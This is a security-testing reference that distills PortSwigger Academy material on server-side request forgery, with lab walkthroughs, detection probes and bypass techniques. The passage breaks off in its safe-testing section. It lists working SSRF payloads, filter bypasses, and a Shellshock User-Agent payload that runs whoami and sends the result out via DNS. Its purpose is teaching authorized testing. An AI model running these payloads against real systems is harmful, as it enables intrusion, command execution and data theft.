# SSRF

Reference-only distillation of PortSwigger Web Security Academy material on
server-side request forgery. This file never grants authorization for any
target: test only systems you own or are explicitly authorized to assess,
inside the authorized scope and program rules. No PortSwigger account was
created and no lab was attempted, solved, or submitted for this distillation.
Summarized in our own words; short phrases and payload strings are quoted
from the official pages.

## Sources — official topic page URL(s) + date read (2026-11-14).

Date read: 2026-11-14. Pages fetched in full via browser.open:

- SSRF topic page (what SSRF is, impact, common attacks, circumventing
  defenses, blind SSRF, hidden attack surface):
  https://portswigger.net/web-security/ssrf
- Blind SSRF sub-page (what blind SSRF is, blind impact, how to find and
  exploit blind SSRF with OAST):
  https://portswigger.net/web-security/ssrf/blind
- SSRF learning path (lesson/lab inventory and levels):
  https://portswigger.net/web-security/learning-paths/ssrf-attacks
- All-labs index (fetched, but renders no lab list without JavaScript):
  https://portswigger.net/web-security/all-labs#server-side-request-forgery-ssrf

Individual lab pages (objectives, levels, and solution steps verified from
official-page search results crawled 2–8 days before the read date; direct
fetches of these six pages hit a 429 rate limit and were not retried — see
Coverage):

- https://portswigger.net/web-security/ssrf/lab-basic-ssrf-against-localhost
- https://portswigger.net/web-security/ssrf/lab-basic-ssrf-against-backend-system/
- https://portswigger.net/web-security/ssrf/lab-ssrf-with-blacklist-filter
- https://portswigger.net/web-security/ssrf/lab-ssrf-with-whitelist-filter
- https://portswigger.net/web-security/ssrf/blind/lab-out-of-band-detection
- https://portswigger.net/web-security/ssrf/blind/lab-shellshock-exploitation?ref=forfoxsake.dev
  (the `?ref=` query string is a search-index artifact; the lab path is
  `/web-security/ssrf/blind/lab-shellshock-exploitation`)
- Open-redirection lab page, URL as cited consistently in lab writeups
  (no official-page search result surfaced it in this pass):
  https://portswigger.net/web-security/ssrf/lab-ssrf-filter-bypass-via-open-redirection

Supporting official Burp documentation surfaced via search (snippets only,
not fetched in full): "Testing for SSRF with Burp Suite", "Testing for blind
SSRF with Burp Suite", and "Getting started with Burp Collaborator" on
portswigger.net. Their snippets corroborate the Intruder sweep method and
the Collaborator polling behaviour described below.

## When and where to test — features/parameters/contexts, when each test applies.

SSRF means the server-side application can be made to issue a request to a
location the tester chooses. PortSwigger's material points at these
situations, in order of how visible they are:

1. Full URLs in request parameters (easiest to spot). The teaching example
   is a stock-check feature: the browser sends a full back-end API URL in a
   parameter (`stockApi`) and the server fetches it and returns the result.
   Any parameter, header, or body field whose value looks like a complete
   URL that the server fetches is the primary candidate. Test the full-URL
   probes first whenever such a parameter exists.
2. Partial URLs in requests. The application may accept only a hostname or
   part of a URL path and assemble the full URL server-side. The attack
   surface can be obvious (the value is recognizably a hostname/path) but
   exploitability as full SSRF is limited because the tester does not
   control the whole requested URL. Test hostname/path injection here, and
   check whether scheme, port, or path separators can be smuggled in.
3. URLs inside data formats. Formats whose specification allows embedded
   URLs that a parser may fetch are candidates. The named example is XML:
   an application parsing XML may be open to XXE injection and to SSRF via
   XXE. Test this lane when the application accepts XML (or other
   URL-bearing structured formats); the XXE topic covers it in depth.
4. SSRF via the Referer header. Server-side analytics software often logs
   the Referer header and visits third-party URLs found in it, e.g. to
   analyse referring pages and anchor text. The Referer header is therefore
   a standing SSRF attack surface even when no parameter carries a URL.
   Both blind labs use this vector. Test it on any page load that the
   application plausibly logs or analyses, especially product/content
   pages.
5. Any feature where the server fetches a remote resource on the user's
   behalf (link previews, feed imports, image/document fetching, webhook
   or callback URLs, file import by URL). PortSwigger's general rule: if
   normal traffic contains a parameter holding a full URL, SSRF is easy to
   find; where it does not, the hidden-surface lanes above (partial URLs,
   data formats, Referer) are where to look.
6. Filtered SSRF behaviour. Where a URL-accepting feature exists together
   with a defense (blocked hostnames, blocked paths, an allowlist, or a
   restriction to the local application), do not stop at the first block:
   the filter-bypass labs exist precisely because these defenses are
   commonly circumventable. Run the Bypass library against each observed
   block, one defense at a time.
7. Blind SSRF. Where the back-end response is never returned in the
   front-end response, the feature can still be SSRF-vulnerable. Test with
   out-of-band detection (see Detection probes) rather than concluding
   "no reflection, no SSRF".

When each test applies, briefly: full-URL and loopback probes apply to any
URL-accepting input; internal-network sweeps apply once a loopback/internal
hit shows the server can reach non-public addresses; filter bypasses apply
only after a block is actually observed (record the exact block first);
redirect-chain tests apply when the filter restricts the fetcher to the
local application or an allowlisted host but the application (or a host you
control) issues redirects; blind/OOB tests apply to every URL-bearing input
and to the Referer header, including inputs whose responses never change.

## Detection probes — ordered minimal-to-deep probes with expected signals (incl. OOB detection via own collaborator, time-delay differentials, error signals).

Work in this order. Stop and record evidence at the first probe that
confirms server-side fetching; deeper probes characterize reach, not
existence.

1. Baseline. Send the feature's normal request unmodified and record the
   response (status, length, timing, body). Every later signal is judged
   against this baseline.
2. Benign external URL (harmless, tester-controlled). Replace the URL value
   with a URL on infrastructure you control (own Collaborator/interactsh
   domain or own web server) and watch for an inbound request. Expected
   signal: an inbound HTTP request and/or DNS lookup from the target, or
   the fetched content reflected in the response. This is the cleanest
   proof that the server fetches attacker-chosen URLs. Use a unique
   subdomain per probe so each callback identifies its own sink.
3. Loopback probe. Point the URL at the server itself:
   `http://localhost/` and `http://127.0.0.1/`. Expected signals: the
   application's own pages or an admin interface returned in the response;
   a redirect; or a status/length change versus baseline. A block message
   (e.g. a "blocked for security reasons" response) is itself a signal:
   it confirms the input is treated as a fetch URL and that a filter
   exists — move to the Bypass library.
4. Error-signal probe. Point the URL at an unroutable or closed address
   (e.g. a non-listening loopback port, an invalid hostname) and compare
   errors. Expected signals: distinct error text, status codes, or timing
   for "connection refused" vs "host not found" vs "timeout" vs "blocked".
   Error differentials map which destinations the fetcher attempted and
   which the filter rejected. Record the exact wording of each error; the
   whitelist lab's solution turns on noticing that the application parses
   the URL, extracts the hostname, and validates it — an error/behaviour
   signal, not a reflection.
5. Internal-network probe. Once loopback fetching is shown, probe a
   private-range address on a plausible internal port (the labs use
   `192.168.0.X:8080`). Expected signal: a response that differs from the
   dead-host baseline for exactly one address (in the lab, a single `200`
   showing an admin interface among the sweep). Sweep methodically (see
   Test case 2) rather than guessing single hosts.
6. Out-of-band (OAST) probe — the reliable blind-SSRF detector.
   PortSwigger teaches OAST as the most reliable way to detect blind SSRF:
   trigger a request to an external system you control and monitor for
   network interactions. With Burp Collaborator, generate a unique domain,
   place it in the candidate input (parameter or Referer header), send the
   request, then poll the Collaborator tab. Expected signals, strongest
   first:
   - An inbound HTTP request from the application to your Collaborator
     domain: confirms SSRF.
   - A DNS lookup for your domain with no following HTTP request: common,
     and still meaningful. It typically means the application attempted
     the HTTP request (causing the lookup) but network-level filtering
     blocked the HTTP connection — infrastructure often allows outbound
     DNS while blocking HTTP to unexpected destinations. Treat DNS-only
     as strong evidence of an attempted fetch, not as full HTTP SSRF;
     re-test with different schemes/ports before concluding.
   - No interaction: not yet a negative. Collaborator polls about every
     60 seconds, and back-end fetching (e.g. analytics) may run
     asynchronously after the front-end response. Poll again, wait, and
     re-send before recording a negative. Use a fresh unique subdomain
     per attempt so stale callbacks cannot mislead.
7. Header-surface OOB probe. Repeat probe 6 with the Collaborator URL in
   the Referer header on ordinary page loads (the blind labs' vector), and
   in other headers the application may log or fetch. The Collaborator
   Everywhere extension (Burp Suite Professional, BApp Store) automates
   injecting Collaborator payloads into headers to find which ones trigger
   callbacks; scope it to the target and browse the application, then
   review Collaborator pingbacks. Expected signal: DNS/HTTP interaction
   attributed to a specific header.
8. Time-delay differentials. NOTE ON PROVENANCE: the fetched PortSwigger
   SSRF pages do not teach timing-based SSRF detection; OAST is the taught
   method. Timing is included here only as a weak secondary signal, never
   as standalone proof: compare response times for a URL that should hang
   (e.g. a non-responsive internal address, or your own slow-responding
   endpoint) against a fast baseline. A consistent, repeatable delay
   differential suggests the server waited on the back-end request, but
   network jitter, retries, and async processing make timing unreliable —
   always confirm with an OOB callback or a reflected response before
   claiming SSRF.
9. Redirect-following probe. Point the URL at an endpoint you control (or
   a local application endpoint) that redirects elsewhere, and observe
   whether the fetcher follows the redirect to a second destination you
   control. Expected signal: a callback at the redirect target, or the
   redirect target's content in the response. If redirects are followed,
   the redirect-chain bypasses apply even when direct internal URLs are
   filtered. Vary redirect codes and protocols (including an http-to-https
   switch during the redirect), as some filters are bypassed by one
   combination and not another.
10. Blind exploitation probes (only after OOB confirmation, and only
    within authorization). A confirmed blind fetch cannot be used to read
    back-end content, but PortSwigger notes it can still probe for other
    vulnerabilities on the server or back-end systems: blindly sweep the
    internal address space with payloads designed to detect well-known
    vulnerabilities, using blind OOB techniques for the signal. See Test
    case 6 (Shellshock) for the taught shape of this, and Safe-testing
    notes for its limits. A second taught avenue is inducing the
    application to connect to a system you control and returning malicious
    responses to its HTTP client — relevant only if the server's HTTP
    implementation itself has an exploitable client-side flaw.

Negative discipline: a probe that returns the baseline response with no
OOB callback is "not detected by this probe", not "not vulnerable" —
especially for blind SSRF, where async processing and egress filtering
suppress signals. Re-test each input with OOB before closing it.

## Test cases — one numbered entry per lab: lab name + level + technique taught + steps + key payload(s). Cover EVERY lab.

All seven labs use the same shop application. The stock-check feature sends
`POST /product/stock` with a `stockApi` parameter holding a full URL, e.g.
`stockApi=http://stock.weliketoshop.net:8080/product/stock/check%3FproductId%3D6%26storeId%3D1`
(the query string is URL-encoded inside the parameter value). Direct
browsing to `/admin` is not permitted; the SSRF must make the request come
from a trusted (local/internal) position. The delete action in the labs is
reaching `/admin/delete?username=carlos` through the SSRF. In authorized
testing, never perform a destructive admin action on a real target: prove
reachability against a harmless endpoint instead (see Safe-testing notes).

### 1. Basic SSRF against the local server — APPRENTICE

Technique taught: plain SSRF against the hosting server via its loopback
interface, exploiting the trust placed in requests that appear to originate
locally.

Steps (per the official solution):

1. Browse to `/admin` and observe that direct access to the admin page is
   refused.
2. Visit a product, click "Check stock", intercept the request in Burp
   Suite, and send it to Burp Repeater.
3. Change the URL in the `stockApi` parameter to `http://localhost/admin`.
   The administration interface is displayed in the response.
4. Read the returned HTML to identify the delete-user URL.
5. Submit that URL in the `stockApi` parameter to deliver the attack.

Key payloads:

- `stockApi=http://localhost/admin`
- `stockApi=http://localhost/admin/delete?username=carlos`

Why it works (official rationale): requests from the local machine are
handled differently — the access-control check may sit in a front-end
component that a loopback connection bypasses; the application may allow
local admin access for disaster recovery; or the admin interface may listen
on a different, externally unreachable port. Any of these turns loopback
SSRF into a critical trust-boundary break.

### 2. Basic SSRF against another back-end system — APPRENTICE

Technique taught: SSRF against other back-end systems on private,
non-routable addresses, found by sweeping the internal range; internal
systems often have weaker security because network topology was assumed to
protect them.

Steps (per the official solution):

1. Visit a product, click "Check stock", intercept the request in Burp
   Suite, and send it to Burp Intruder.
2. Change the `stockApi` parameter to `http://192.168.0.1:8080/admin`,
   highlight the final octet (`1`), and mark it as the payload position.
3. In the Payloads panel, set payload type to Numbers, From 1, To 255,
   Step 1.
4. Start the attack.
5. Sort the results by status code. A single entry returns `200` and shows
   an admin interface; the rest differ (dead hosts / errors).
6. Send that request to Burp Repeater and change the path in `stockApi`
   to `/admin/delete?username=carlos`.

Key payloads:

- `stockApi=http://192.168.0.1:8080/admin` (sweep the final octet 1–255)
- `stockApi=http://192.168.0.<found>:8080/admin/delete?username=carlos`

Supporting Burp guidance (official docs snippet): identify a request that
both fetches data from another back-end system and uses user-controllable
input to choose where from; add the payload position at the last octet
(`192.168.0.§0§:8080`); strip path/query/fragment to the root when
enumerating hosts; use a Sniper attack with a Numbers payload; then use
Intruder again to enumerate directories on an interesting host.

General form from the topic page: `stockApi=http://192.168.0.68/admin`
against a back-end admin interface at that private address.

### 3. Blind SSRF with out-of-band detection — PRACTITIONER

Technique taught: detecting blind SSRF — where the back-end response is
never returned — using OAST via Burp Collaborator, with the Referer header
as the injection point (server-side analytics software fetches the URL in
the Referer header when a product page loads).

Steps (per the official solution):

1. Visit a product, intercept the request in Burp Suite, and send it to
   Burp Repeater.
2. In Repeater, select the Referer header, right-click, and choose
   "Insert Collaborator Payload" to replace the original domain with a
   Burp Collaborator generated domain. Send the request.
3. Go to the Collaborator tab and poll for interactions.
4. Observe DNS and HTTP interactions initiated by the application as a
   result of the payload. The inbound HTTP request confirms SSRF.

Key payloads:

- `Referer: https://<unique-collaborator-subdomain>.oastify.com/`
  (Collaborator domains vary; use the generated payload verbatim.)

Notes: the lab platform's firewall blocks interactions between labs and
arbitrary external systems, so the lab requires Burp Collaborator's
default public server. In authorized testing, use your own Collaborator /
OAST infrastructure. Poll more than once — fetching may be asynchronous
and Collaborator polls on an interval (about 60 seconds).

### 4. SSRF with blacklist-based input filter — PRACTITIONER

Technique taught: bypassing two weak blacklist defenses — one blocking
loopback hostnames, one blocking a sensitive path — with an alternative IP
representation and double URL-encoding.

Steps (per the official solution):

1. Visit a product, click "Check stock", intercept the request in Burp
   Suite, and send it to Burp Repeater.
2. Change the URL in the `stockApi` parameter to `http://127.0.0.1/` and
   observe that the request is blocked.
3. Bypass the block by changing the URL to `http://127.1/`.
4. Change the URL to `http://127.1/admin` and observe that the URL is
   blocked again (the second defense targets the path).
5. Obfuscate the "a" in `admin` by double-URL encoding it to `%2561`
   (`a` → `%61`; `%` → `%25`; hence `%2561`) to reach the admin
   interface, then use the same obfuscation on the delete URL.

Key payloads:

- Blocked: `stockApi=http://127.0.0.1/`
- Host bypass: `stockApi=http://127.1/`
- Blocked again: `stockApi=http://127.1/admin`
- Full bypass: `stockApi=http://127.1/%2561dmin`
- Delete: `stockApi=http://127.1/%2561dmin/delete?username=carlos`

Lesson: test each defense separately. The first bypass proves the hostname
filter is string-based; the second block proves a path filter also exists;
the double-encoding bypass works because the filter sees `%2561` (not
`admin`) while a later decoding step restores `a` before the request is
made. Single URL-encoding (`%61`) is also worth trying first in the wild —
here the filter already accounts for it, which is why double-encoding is
needed.

### 5. SSRF with filter bypass via open redirection vulnerability — PRACTITIONER

Technique taught: bypassing a filter that restricts the fetcher to the
local application by chaining an open-redirection flaw in the same
application: the filter validates the first URL, the redirect delivers the
second, unvalidated one.

Setup: the stock checker is restricted to only accessing the local
application, so a direct internal URL is refused. The application has an
open redirect: the "next product" feature takes a `path` parameter and
places it into the `Location` header of a redirect response, e.g.
`GET /product/nextProduct?currentProductId=6&path=http://evil-user.net`
redirects to `http://evil-user.net`.

Steps (per the official solution):

1. Visit a product, click "Check stock", intercept the request in Burp
   Suite, and send it to Burp Repeater.
2. Tamper with the `stockApi` parameter and observe that the server cannot
   be made to issue the request directly to a different host.
3. Click "next product" and observe that the `path` parameter is placed
   into the `Location` header of a redirection response — an open
   redirection.
4. Feed a URL exploiting the open redirect into `stockApi`, redirecting to
   the admin interface:
   `/product/nextProduct?path=http://192.168.0.12:8080/admin`
5. Observe that the stock checker follows the redirection and returns the
   admin page.
6. Amend the path to delete the target user:
   `/product/nextProduct?path=http://192.168.0.12:8080/admin/delete?username=carlos`

Key payloads:

- `stockApi=/product/nextProduct?path=http://192.168.0.12:8080/admin`
- `stockApi=/product/nextProduct?path=http://192.168.0.12:8080/admin/delete?username=carlos`
- Fuller form with the product parameter (also valid):
  `stockApi=/product/nextProduct?currentProductId=1&path=http://192.168.0.12:8080/admin`
- Topic-page form (absolute URL, different internal host):
  `stockApi=http://weliketoshop.net/product/nextProduct?currentProductId=6&path=http://192.168.0.68/admin`

Requirement: the back-end HTTP client must follow redirects. The bypass
works because validation happens once, on the supplied URL, and is never
re-applied to the redirect destination.

### 6. Blind SSRF with Shellshock exploitation — EXPERT

Technique taught: exploiting blind SSRF to reach an unpatched internal
server and achieve command execution via Shellshock (CVE-2014-6271 class:
a vulnerable shell executes trailing commands in a crafted function
definition passed through an environment variable / header), exfiltrating
the result out-of-band via DNS.

Setup: as in Test case 3, analytics software fetches the URL in the
Referer header. The internal target is a server in the `192.168.0.X`
range on port 8080 that is vulnerable to Shellshock. The goal in the lab
is to exfiltrate the OS username.

Steps (per the official solution; middle steps partially truncated in the
sources available — see Coverage):

1. In Burp Suite Professional, install the Collaborator Everywhere
   extension from the BApp Store.
2. Scope the extension to the lab target and browse the application
   (visiting products) so Collaborator payloads are injected into headers;
   review the resulting Collaborator pingbacks to confirm which headers
   (Referer, User-Agent) reach back-end processing.
3. Send the request for a product page to Burp Intruder.
4. Generate a unique Burp Collaborator payload and place it into the
   Shellshock payload (below), delivered in the `User-Agent` header —
   the header the internal server passes into a shell environment.
5. Change the `Referer` header to `http://192.168.0.1:8080`, highlight
   the final octet (`1`), and mark it as the payload position.
6. In the Payloads panel, set payload type to Numbers, From 1, To 255,
   Step 1, and start the attack.
7. Poll the Collaborator tab. A DNS lookup arrives whose subdomain
   contains the OS username, e.g. `<username>.<collaborator-domain>`.

Key payloads:

- Shellshock payload in `User-Agent`:
  `() { :; }; /usr/bin/nslookup $(whoami).BURP-COLLABORATOR-SUBDOMAIN`
  (replace `BURP-COLLABORATOR-SUBDOMAIN` with the generated Collaborator
  domain; the command output, `whoami`, is embedded in the DNS name so
  the result arrives as a DNS interaction.)
- SSRF driver in `Referer` (swept): `Referer: http://192.168.0.1:8080`
  with the final octet swept 1–255.

Notes: this is the only lab whose payload executes a command, and only
against a deliberately vulnerable internal lab host. In authorized
testing, do NOT run command-execution payloads against real internal
systems: prove the blind SSRF with a plain OOB callback and report the
internal reach; command execution is out of bounds for a safe hunt (see
Safe-testing notes). The lab firewall note from Test case 3 applies here
too (public Collaborator server required inside the Academy).

### 7. SSRF with whitelist-based input filter — EXPERT

Technique taught: bypassing a whitelist (allowlist) filter by exploiting
inconsistencies between how the filter parses a URL and how the back-end
HTTP client parses it — combining embedded credentials (`@`), a URL
fragment (`#`), and double URL-encoding.

Setup: the application parses the supplied URL, extracts the hostname, and
validates it against a whitelist requiring the host
`stock.weliketoshop.net`. A direct loopback URL is rejected.

Steps (per the official solution; steps 4–5 wording was truncated in the
available sources — the probe logic is recorded here, see Coverage):

1. Visit a product, click "Check stock", intercept the request in Burp
   Suite, and send it to Burp Repeater.
2. Change the URL in the `stockApi` parameter to `http://127.0.0.1/` and
   observe that the application parses the URL, extracts the hostname,
   and validates it against a whitelist (it is rejected).
3. Change the URL to `http://username@stock.weliketoshop.net/` and
   observe that it is accepted — the URL parser supports embedded
   credentials, so text before `@` is treated as userinfo and the host
   after `@` satisfies the whitelist.
4. Probe fragment handling with `#`: test how the parser treats a `#`
   placed to cut off the whitelisted host, observing the change in
   behaviour/error that reveals the parser differential.
5. Double-URL encode the `#` to `%2523` and observe the suspicious
   response this produces — the filter and the HTTP client now disagree
   about where the URL ends.
6. Deliver the combined bypass (below) to reach the admin interface and
   delete the target user.

Key payloads:

- Rejected: `stockApi=http://127.0.0.1/`
- Userinfo probe (accepted): `stockApi=http://username@stock.weliketoshop.net/`
- Final bypass:
  `stockApi=http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos`

How the final payload works: the filter-side parse sees a URL whose host
is the whitelisted `stock.weliketoshop.net` (with userinfo before `@`),
while the fetching side decodes `%2523` → `%23` → `#`, so everything
from the `#` onward is treated as a fragment and the effective request
goes to `localhost` (port 80) with the `/admin/delete?...` path. The
general lesson is the parser differential itself: any place where
validation and fetching disagree on userinfo, fragments, encoding, or
host extraction is a bypass candidate.

## Bypass library — grouped by defense: SSRF filter bypasses (URL parser differentials, redirects, DNS/decimal/hex/octal IP forms, 0.0.0.0/0177 forms, @ tricks, fragment handling, allowlist bypasses, blacklist bypasses).

Every bypass below is taught on the fetched official pages, except items
explicitly marked NOT TAUGHT — those are recorded so the hunter does not
mistake absence for coverage. Do not treat NOT TAUGHT items as
PortSwigger-attested; verify them against another reputable source before
use.

### A. Blacklist-based input filters (blocklist of hostnames / paths)

Applies when input containing hostnames like `127.0.0.1` or `localhost`,
or sensitive URLs like `/admin`, is blocked. Taught bypasses:

1. Alternative IP representations of `127.0.0.1`:
   - Decimal (single 32-bit integer): `2130706433`
     → `http://2130706433/`
   - Octal (note the leading `0`, including the `0177...` form):
     `017700000001` → `http://017700000001/`
   - Shortened / truncated form: `127.1` → `http://127.1/`
     (also the form used in the blacklist lab).
   - The same idea generalizes to other loopback/private addresses: try
     dropping zero octets and alternate numeric bases for any blocked
     literal IP.
2. Attacker-controlled domain resolving to loopback. Register a domain
   that resolves to `127.0.0.1`; PortSwigger names
   `spoofed.burpcollaborator.net` for this purpose.
   → `http://spoofed.burpcollaborator.net/` (resolves to loopback).
   Use your own equivalent domain in authorized testing.
3. Obfuscate blocked strings with URL encoding or case variation:
   - URL-encode blocked characters, e.g. `a` → `%61`.
   - Double-URL-encode when single encoding is itself caught, e.g.
     `a` → `%2561` (the blacklist lab's path bypass:
     `http://127.1/%2561dmin`).
   - Case variation on blocked host/path strings, e.g. mixed-case
     `localhost` / `ADMIN` spellings, where the filter is case-sensitive
     but the resolver/router is not.
   - Encode progressively: try one character first (as in the lab, only
     the `a`), then more, to learn exactly what the filter matches.
4. Attacker-controlled redirect. Supply a URL you control that redirects
   to the target URL. Try different redirect codes and different
   protocols for the target URL; switching from `http:` to `https:` during
   the redirect has bypassed some anti-SSRF filters.

### B. Whitelist / allowlist-based input filters (parser differentials)

Applies when only inputs matching permitted values are allowed — the
filter may require a match at the beginning of the input or contained
within it. The bypass class is inconsistency in URL parsing: the filter
and the fetching code interpret the same string differently. Taught
techniques (usable singly or combined):

1. Embedded credentials with `@`. Anything before `@` in the authority
   is userinfo (username/password), not the host:
   `https://expected-host:fakepassword@evil-host`
   A filter checking the start of the string sees the expected host; the
   fetcher connects to the host after `@`. Probe form:
   `http://username@stock.weliketoshop.net/` (accepted in the lab).
2. URL fragment with `#`. The `#` starts a fragment, which some parsers
   discard:
   `https://evil-host#expected-host`
   A filter scanning for the expected host finds it after `#`; the
   fetcher requests `evil-host`. In the lab the fragment is weaponized
   in the opposite direction (see §E).
3. DNS naming hierarchy. Place the required string inside a fully
   qualified name you control:
   `https://expected-host.evil-host`
   A substring/prefix check sees the expected host; DNS resolution goes
   to your domain. (Requires controlling `evil-host` DNS.)
4. URL-encoding confusion. Encode characters so the filter's parse and
   the fetcher's parse diverge — particularly effective when the filter
   handles encoded characters differently from the code performing the
   back-end request. Includes double-encoding: some servers recursively
   URL-decode input, creating further discrepancies. Lab form: `#`
   double-encoded as `%2523`.
5. Combinations. The whitelist lab's working payload combines all three:
   userinfo (`@`) + fragment (`#`, double-encoded) + encoding
   (`%2523`):
   `http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos`
   Always try combinations after single techniques fail: the differential
   often needs two disagreements at once.

### C. Redirect-based bypasses (filter validates once, fetcher follows on)

1. Open-redirection chain (Test case 5). Find an open redirect on an
   allowed host (the lab's: `path` parameter reflected into the
   `Location` header), then point the SSRF input at the redirect URL
   with the internal target as the redirect destination. The filter
   approves the first URL; the fetcher follows to the second.
   Requirement: the back-end HTTP client follows redirects.
2. Own redirector (from §A.4). Host a redirect on a permitted/neutral
   URL that bounces to the internal target; vary status codes and
   schemes (http→https switch noted as effective against some filters).
3. General rule taught by both: any defense that validates only the
   initially supplied URL, without re-validating redirect destinations,
   is bypassable wherever a redirect (local open redirect or remote
   redirector) can be chained.

### D. DNS-based forms

- Own domain resolving to a blocked address (loopback): taught (§A.2),
  including `spoofed.burpcollaborator.net`.
- DNS rebinding / TOCTOU (validator resolves a public IP, fetcher
  re-resolves to an internal IP): NOT TAUGHT on the fetched PortSwigger
  SSRF pages, and no Academy SSRF lab for it was found (see Coverage).
  Do not cite PortSwigger SSRF material for this technique.

### E. Fragment handling (`#`, `%23`, `%2523`)

- Raw `#` truncates the URL for parsers that honour fragments; text
  after it is not sent as part of the request target.
- Single-encoded `%23` may survive one parse and become `#` after a
  decode step.
- Double-encoded `%2523` survives a filter that decodes once (it still
  sees `%23`, not `#`), then becomes `#` on a second decode by the
  fetching code — the whitelist lab's core trick.
- Probe sequence: raw `#` first (learn whether the parser honours
  fragments), then `%23`, then `%2523`, watching for the response change
  that reveals which component decoded what.

### F. `@` tricks (userinfo confusion)

- `http://allowed-host@attacker-host/` — real host is after the last `@`.
- `http://attacker-host@allowed-host/` — used in reverse when the filter
  extracts the host after `@` but the fetcher is confused by encoding
  or fragments (lab form, combined with `%2523`).
- With password: `https://expected-host:fakepassword@evil-host`.
- Encode the `@` itself (`%40`) as a variant when a filter blocks raw
  `@` but the fetcher decodes before parsing. (Encoding-confusion
  principle is taught; this specific `%40` variant follows from it.)

### G. IP-literal forms — attested vs not covered

- Attested on the fetched pages: decimal `2130706433`, octal
  `017700000001`, shortened `127.1`, literal `127.0.0.1`, `localhost`.
- NOT TAUGHT on the fetched pages (do not attribute to PortSwigger SSRF
  material): hexadecimal IP form (`0x7f000001`), `0.0.0.0` as a loopback
  substitute, IPv6 loopback (`[::1]`), mixed forms such as `0177.0.0.1`
  or `127.0.1`, and Unicode/overlong host tricks. The `0177...` family
  is covered only via the full octal form `017700000001` above.
- Cloud metadata endpoints (e.g. `169.254.169.254`): NOT mentioned on
  the fetched SSRF topic/blind pages. They belong to other PortSwigger
  topics (e.g. XXE-to-SSRF); do not present them as SSRF-topic-taught.

### H. Method: isolating which defense blocked you

1. Send the plain blocked value; record the exact block response.
2. Change one element at a time (host form, then path encoding, then
   scheme, then redirect) and record which change flips the response.
3. The blacklist lab demonstrates the pattern: host bypass first
   (`127.1`), then the second block reveals a path filter, then the
   path bypass (`%2561`). Never assume a single defense — stacked
   filters are the norm in the labs and in the wild.

## Payloads — grouped functional payload strings.

Replace lab hostnames/addresses with the authorized target's equivalents.
`stockApi` is the lab parameter name; substitute the real parameter, header,
or field under test.

### Loopback / same-server

- `http://localhost/admin`
- `http://localhost/admin/delete?username=carlos`
- `http://127.0.0.1/`
- `http://127.0.0.1/admin`
- `http://localhost:80/admin` (explicit port; the whitelist lab uses
  `localhost:80` in its final payload)

### Internal / back-end systems

- `http://192.168.0.68/admin` (topic-page example)
- `http://192.168.0.1:8080/admin` (sweep final octet 1–255)
- `http://192.168.0.12:8080/admin` (open-redirect lab target)
- `http://192.168.0.12:8080/admin/delete?username=carlos`

### Alternative IP representations (blacklist bypass)

- `http://127.1/`
- `http://127.1/admin`
- `http://2130706433/`
- `http://017700000001/`
- `http://spoofed.burpcollaborator.net/` (resolves to 127.0.0.1)

### Encoding / obfuscation (blacklist bypass)

- `http://127.1/%2561dmin`
- `http://127.1/%2561dmin/delete?username=carlos`
- Single-encoding probe: `http://127.1/%61dmin` (try before double)
- Case-variation probe: mixed-case spellings of blocked strings, e.g.
  `http://LOCALHOST/` / `http://LoCaLhOsT/` (filter-dependent)

### Allowlist / parser-differential (whitelist bypass)

- `http://username@stock.weliketoshop.net/` (userinfo probe)
- `https://expected-host:fakepassword@evil-host` (generic `@` form)
- `https://evil-host#expected-host` (generic `#` form)
- `https://expected-host.evil-host` (generic DNS-hierarchy form)
- `http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos`
  (combined lab bypass)

### Redirect chains

- `http://weliketoshop.net/product/nextProduct?currentProductId=6&path=http://192.168.0.68/admin`
  (topic-page form)
- `/product/nextProduct?path=http://192.168.0.12:8080/admin`
- `/product/nextProduct?path=http://192.168.0.12:8080/admin/delete?username=carlos`
- `/product/nextProduct?currentProductId=1&path=http://192.168.0.12:8080/admin`
- Own redirector: `http://<own-domain>/redir` → 302 to the internal
  target (vary code and http/https across attempts)

### Blind / out-of-band detection

- `Referer: https://<unique-collaborator-subdomain>.oastify.com/`
- Any URL parameter value: `https://<unique-collaborator-subdomain>/`
  (unique subdomain per probe; poll Collaborator for DNS + HTTP)
- DNS-only reading: a lookup with no HTTP request still indicates an
  attempted fetch blocked at the network layer (see Detection probe 6).

### Blind exploitation (lab-only; see Safe-testing notes)

- `User-Agent: () { :; }; /usr/bin/nslookup $(whoami).BURP-COLLABORATOR-SUBDOMAIN`
- `Referer: http://192.168.0.1:8080` (sweep final octet 1–255)

### Original (benign) request shape, for reference

- `POST /product/stock` with body
  `stockApi=http://stock.weliketoshop.net:8080/product/stock/check%3FproductId%3D6%26storeId%3D1`

## Impact notes — what a confirmed finding proves.

From the topic and blind-SSRF pages, in the order a report should argue
them:

- Unauthorized action or data access inside the organization — in the
  vulnerable application itself or on other back-end systems it can
  reach. This is the baseline SSRF impact.
- Trust-boundary escalation. SSRF exploits trust relationships: requests
  from the local machine, or from inside the private network, are treated
  as more trusted than external requests. A confirmed loopback/internal
  fetch proves the tester can act from the trusted position, which is
  what makes SSRF critical even when the fetched content looks mundane.
- Administrative-function access without authentication, where admin
  interfaces trust local/internal origins (front-end check bypass,
  disaster-recovery local access, or admin listeners on internal-only
  ports). The labs demonstrate this with the `/admin` interface.
- Weaker internal systems exposed. Back-end systems on private addresses
  are often protected only by topology and may expose sensitive
  functionality without authentication to anyone who can reach them —
  SSRF supplies that reach.
- Arbitrary command execution, in some situations. The topic page states
  SSRF can in some cases allow arbitrary command execution; the blind
  page adds that blind SSRF, despite its one-way nature, can sometimes
  be exploited to full remote code execution (taught via the Shellshock
  chain against an unpatched internal server).
- Onward attacks appearing to originate from the host organization.
  Forcing connections to external third-party systems can make malicious
  onward attacks appear to come from the vulnerable application's
  infrastructure.
- Blind SSRF impact is often lower than fully informed SSRF because of
  its one-way nature: it cannot trivially retrieve sensitive data from
  back-end systems. A blind finding proves server-side fetching and
  internal reach; data retrieval or RCE must be demonstrated separately
  (or explicitly scoped as not demonstrated) rather than assumed.
- What a DNS-only OOB signal proves: the application attempted a fetch
  of the supplied domain (lookup issued, HTTP blocked by egress
  filtering). It proves URL-driven outbound resolution, not full HTTP
  SSRF — report the rung reached, not a rung higher.

## Safe-testing notes — no destructive commands, no real SSRF pivoting to sensitive internal services beyond proving reachability to harmless endpoints, OOB only via own infrastructure, no file writes outside own test objects.

- Authorization first. SSRF testing touches internal network positions;
  test only in-scope, authorized targets, and follow program rules on
  internal-network probing, scanning, and rate limits. The Academy labs
